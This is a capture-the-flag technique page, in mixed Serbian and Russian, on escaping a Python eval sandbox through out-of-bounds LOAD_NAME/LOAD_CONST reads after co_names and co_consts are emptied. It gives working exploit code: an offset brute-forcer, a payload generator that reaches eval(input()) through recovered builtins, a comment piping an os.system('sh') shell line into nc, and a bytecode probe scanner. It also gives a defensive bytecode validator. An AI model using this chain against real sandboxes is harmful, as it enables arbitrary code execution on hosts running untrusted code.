# <span class="translation-source-anchor" id="load_name--load_const-opcode-oob-read"></span>OOB čitanje LOAD_NAME / LOAD_CONST opkoda

{{#include ../../../banners/hacktricks-training.md}}

Ova stranica prilagođava originalni prikaz rešenja za HITCON CTF 2022 „V O I D“ i lanac eksploatacije autora Splitline-a.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="tldr"></span>Ukratko <a href="#tldr-2" id="tldr-2"></a>

Operand za `LOAD_NAME` ili `LOAD_CONST` može da čita izvan namerno skraćene torke `co_names` ili `co_consts`. U ovom izazovu koriste se nedostupna lažna imena sve dok se u obližnjem unosu ne pronađe korisni atribut, kao što je `__getattribute__`.<sup>[[1]](#references)</sup>

U preostalom delu korisnog opterećenja ponovo se koristi tako dobijeno ime za izradu izlaska iz sandboxa.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="overview"></span>Pregled <a href="#overview-1" id="overview-1"></a>

Omotač izazova je kratak: kompajlira jedan izraz pre nego što ga evaluira:<sup>[[1]](#references)</sup>

```python
source = input('>>> ')
if len(source) > 13337: exit(print(f"{'L':O<13337}NG"))
code = compile(source, '∅', 'eval').replace(co_consts=(), co_names=())
print(eval(code, {'__builtins__': {}}))
```

Ulaz se kompajlira u Python kodni objekat, a zatim omotač zamenjuje njegove `co_consts` i `co_names` praznim torkama pre poziva `eval`.<sup>[[1]](#references)[[5]](#references)</sup>

Svako generisano uputstvo koje i dalje indeksira jednu od ovih tabela može da sruši interpreter ili otkrije pokazivač na susedni objekat, u zavisnosti od verzije i izgradnje.<sup>[[1]](#references)</sup>

### Čitanje van granica <a href="#out-of-bound-read" id="out-of-bound-read"></a>

Kako dolazi do segmentacione greške?

Za izraz liste kao što je `[a, b, c]`, kompajler generiše uzastopna uputstva `LOAD_NAME` sa operandima:<sup>[[1]](#references)[[2]](#references)</sup>

```
  1           0 LOAD_NAME                0 (a)
              2 LOAD_NAME                1 (b)
              4 LOAD_NAME                2 (c)
              6 BUILD_LIST               3
              8 RETURN_VALUE
```

Ako se `co_names` zameni sa `()`, bajtkod i dalje sadrži `LOAD_NAME 2`; pristuporke torci bez provere zato može da preuzme pokazivač izvan torke, umesto da podigne izuzetak `IndexError`.<sup>[[1]](#references)[[3]](#references)</sup>

`LOAD_NAME` i `LOAD_CONST` su osnovne primitivne operacije: njihovi celobrojni operandi biraju unose iz `co_names` i `co_consts`, redom.<sup>[[1]](#references)[[2]](#references)</sup>

U CPython-ovoj dispečerskoj logici, `LOAD_CONST` preuzima izabrani unos torke i stavlja ga na stek; verzije za izdavanje koriste pristuporku torci bez provere:<sup>[[3]](#references)</sup>

```c
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

Ispitajte rastuće operande za `LOAD_NAME` u ciljnom interpreteru da biste pronašli korisne unose. Splitline je u okruženju izazova uočio korisne pomeraje veće od 700, ali raspored zavisi od izgradnje; program za otklanjanje grešaka može pomoći pri pregledu okolne memorije.<sup>[[1]](#references)</sup>

### Izrada eksploatacije <a href="#generating-the-exploit" id="generating-the-exploit"></a>

Kada neki pomeraj daje korisno ime, smestite pretragu van opsega u nedostupan izraz, a zatim se pozovite na isti slot `co_names` iz dostupnog pristupa atributu.<sup>[[1]](#references)</sup>

Na primer, ako pomeraj 5 daje `__getattribute__`, zadržite to ime u slotu 5 dok lažna grana obavlja korisnu pretragu:<sup>[[1]](#references)</sup>

```python
[a,b,c,d,e,__getattribute__] if [] else [
    [].__getattribute__
    # you can get the __getattribute__ method of list object now!
]
```

> Pronađeni tekst ne mora biti `__getattribute__`; u slot može da se smesti bilo koji identifikator koji služi korisnom opterećenju.<sup>[[1]](#references)</sup>

Kompajler ponovo koristi isti slot u `co_names` za ponovljena pojavljivanja istog imena, kao što pokazuje disasemblirani kod:<sup>[[1]](#references)[[2]](#references)</sup>

```python
              0 BUILD_LIST               0
              2 POP_JUMP_IF_FALSE       20
        >>    4 LOAD_NAME                0 (a)
        >>    6 LOAD_NAME                1 (b)
        >>    8 LOAD_NAME                2 (c)
        >>   10 LOAD_NAME                3 (d)
        >>   12 LOAD_NAME                4 (e)
        >>   14 LOAD_NAME                5 (__getattribute__)
             16 BUILD_LIST               6
             18 RETURN_VALUE
             20 BUILD_LIST               0
        >>   22 LOAD_ATTR                5 (__getattribute__)
             24 BUILD_LIST               1
             26 RETURN_VALUE
```

Pošto `LOAD_ATTR` takođe razrešava ime preko `co_names`, dostupna grana može ponovo da koristi taj slot; pakovani operandi u novijim verzijama CPython-a opisani su u napomenama o verzijama u nastavku.<sup>[[1]](#references)[[2]](#references)</sup>

Mali nenegativni celi brojevi mogu da se konstruišu iz logičkih izraza bez konstanti:<sup>[[1]](#references)</sup>

- 0: nije \[\[]]
- 1: не \[]
- 2: (не \[]) + (не \[])
- ...

### <span class="translation-source-anchor" id="exploit-script"></span>Скрипт эксплойта <a href="#exploit-script-1" id="exploit-script-1"></a>

В исходном эксплойте использовались имена, а не константы, чтобы уложиться в ограничение длины в задании.<sup>[[1]](#references)</sup>

Этот вспомогательный код перебирает смещения имён-кандидатов, создавая объект кода с пустым кортежем `co_names`.<sup>[[1]](#references)</sup>

```python
from types import CodeType
from opcode import opmap
from sys import argv


class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k


if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), '<sandbox>', '<eval>', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

Приведённый ниже генератор сопоставляет найденные смещения именам и формирует полезную нагрузку на уровне исходного кода.<sup>[[1]](#references)</sup>

```python
import sys
import unicodedata


class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'


_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var


source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565758596061626364656667686970717273
```

В общих чертах созданная полезная нагрузка получает глобальные переменные функции, восстанавливает `builtins` и вызывает `eval(input())`.<sup>[[1]](#references)</sup>

```python
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
  getattr(
    getattr(
      [].__getattribute__('__class__'),
    '__base__'),
  '__subclasses__'
  )()[-2],
'__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

---

### <span class="translation-source-anchor" id="version-notes-and-affected-opcodes-python-311313"></span>Примечания по версиям и затронутые опкоды (Python 3.11–3.13)

- В CPython 3.11–3.13 инструкции по-прежнему используют целочисленные операнды для индексации таблиц констант и имён объекта кода. Если один из кортежей короче указанного индекса, непроверенный доступ может прочитать указатель на соседний объект, вызвать сбой или выполнить над ним операцию; точное поведение зависит от сборки интерпретатора.<sup>[[2]](#references)[[3]](#references)</sup>
  - `LOAD_CONST consti` и (начиная с 3.12) `RETURN_CONST consti` считывают `co_consts[consti]`.<sup>[[2]](#references)</sup>
  - К таблице имён напрямую обращаются `LOAD_NAME`, `STORE_NAME`, `DELETE_NAME`, `STORE_GLOBAL`, `DELETE_GLOBAL`, `IMPORT_NAME`, `IMPORT_FROM`, `STORE_ATTR`, `DELETE_ATTR`, а также (начиная с 3.12) `LOAD_FROM_DICT_OR_GLOBALS`.<sup>[[2]](#references)</sup>
  - `LOAD_GLOBAL namei` и `LOAD_ATTR namei` используют `co_names[namei >> 1]`; младший бит управляет документированным поведением NULL/метода. (Начиная с 3.12) `LOAD_SUPER_ATTR namei` использует `co_names[namei >> 2]` и кодирует два флага в младших битах.<sup>[[2]](#references)</sup>
- В Python 3.11+ появились адаптивные/встроенные кэши, добавляющие скрытые записи `CACHE` между инструкциями. При создании `co_code` необходимо учитывать эти записи в байткоде, написанном вручную.<sup>[[2]](#references)</sup>

Практический вывод: раскладка байткода и найденные смещения зависят от версии и сборки. Прежде чем полагаться на этот метод и созданную с его помощью полезную нагрузку, проверьте их на целевой версии CPython.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="quick-scanner-for-useful-oob-indexes-311312-compatible"></span>Быстрый поиск полезных индексов за границами массива (совместимо с 3.11+/3.12+)

Если вы предпочитаете искать интересующие объекты непосредственно в байткоде, а не в исходном коде высокого уровня, можно создавать минимальные объекты кода и перебирать индексы. Вспомогательный код ниже вставляет встроенные кэши в соответствии с метаданными `dis` целевого интерпретатора.<sup>[[2]](#references)</sup>

```python
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),          # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

Napomene
- Чтобы проверить имена, замените `LOAD_CONST` на `LOAD_NAME`/`LOAD_GLOBAL`/`LOAD_ATTR` и скорректируйте использование стека и упакованный операнд для целевого опкода.<sup>[[2]](#references)</sup>
- При необходимости используйте `EXTENDED_ARG` или несколько байтов `arg`, чтобы обратиться к индексам >255. Этот вспомогательный код выдаёт только младший байт операнда, поэтому для больших индексов потребуется вручную формировать байты или использовать несколько загрузок.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="minimal-bytecode-only-rce-pattern-co_consts-oob--builtins--evalinput"></span>Минимальный шаблон RCE только на байткоде (выход за границы co_consts → builtins → eval/input)

Определив индекс `co_consts`, который соответствует модулю builtins, можно восстановить `eval(input())` без `co_names`, манипулируя стеком. В материалах официального CTF B01lers 2024 `awpcode` описан тот же шаблон чтения за границами массива.<sup>[[4]](#references)</sup>

```python
# Build co_code that:
# 1) LOAD_CONST <builtins_idx> → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

Этот подход, использующий только стек, полезен, когда задание даёт полный контроль над `co_code`, но требует, чтобы `co_consts=()` и `co_names=()`; он позволяет обойти приёмы на уровне исходного кода и уменьшить полезную нагрузку с помощью операций со стеком байткода и построителей кортежей.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="defensive-checks-and-mitigations-for-sandboxes"></span>Odbrambene provere i mere za ublažavanje rizika u izolovanim okruženjima

Ako pišete Python sandbox koji kompajlira ili izvršava nepouzdan kod, nemojte se oslanjati na CPython da proverava granice indeksa torki koje koristi bajtkod. Proverite objekte koda pre njihovog izvršavanja.<sup>[[2]](#references)[[3]](#references)</sup>

Praktični validator (odbacuje pristup van granica za co_consts/co_names).<sup>[[2]](#references)</sup>

```python
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, '<sandbox>', 'exec')
# c = c.replace(co_consts=(), co_names=())       # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

Dodatne ideje za ublažavanje rizika
- Nemojte dozvoljavati proizvoljan `CodeType.replace(...)` nad nepouzdanim unosom ili dodajte stroge strukturne provere dobijenog objekta koda.
- Razmotrite izvršavanje nepouzdanog koda u zasebnom procesu uz izolaciju na nivou operativnog sistema (seccomp, job objekti, kontejneri), umesto oslanjanja na semantiku CPython-a.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Splitlineov prikaz rešenja za HITCON CTF 2022 „V O I D“ (poreklo ove tehnike i opšti tok eksploatacije)](https://blog.splitline.tw/hitcon-ctf-2022/)
- [2] [Dokumentacija za Python 3.13 `dis` (indeksi bajtkoda, upakovani operandi imena i ugrađeni keševi)](https://docs.python.org/3.13/library/dis.html)
- [3] [Makroi za pristup torkama u CPython 3.13.5 (`GETITEM`)](https://github.com/python/cpython/blob/v3.13.5/Python/ceval_macros.h#L133-L143)
- [4] [Prikaz rešenja izazova `awpcode` sa B01lers CTF 2024 (CygnusX)](https://github.com/b01lers/b01lers-ctf-2024-public/tree/main/misc/awpcode)
- [5] [Python C API: Objekti koda](https://docs.python.org/3/c-api/code.html)

{{#include ../../../banners/hacktricks-training.md}}
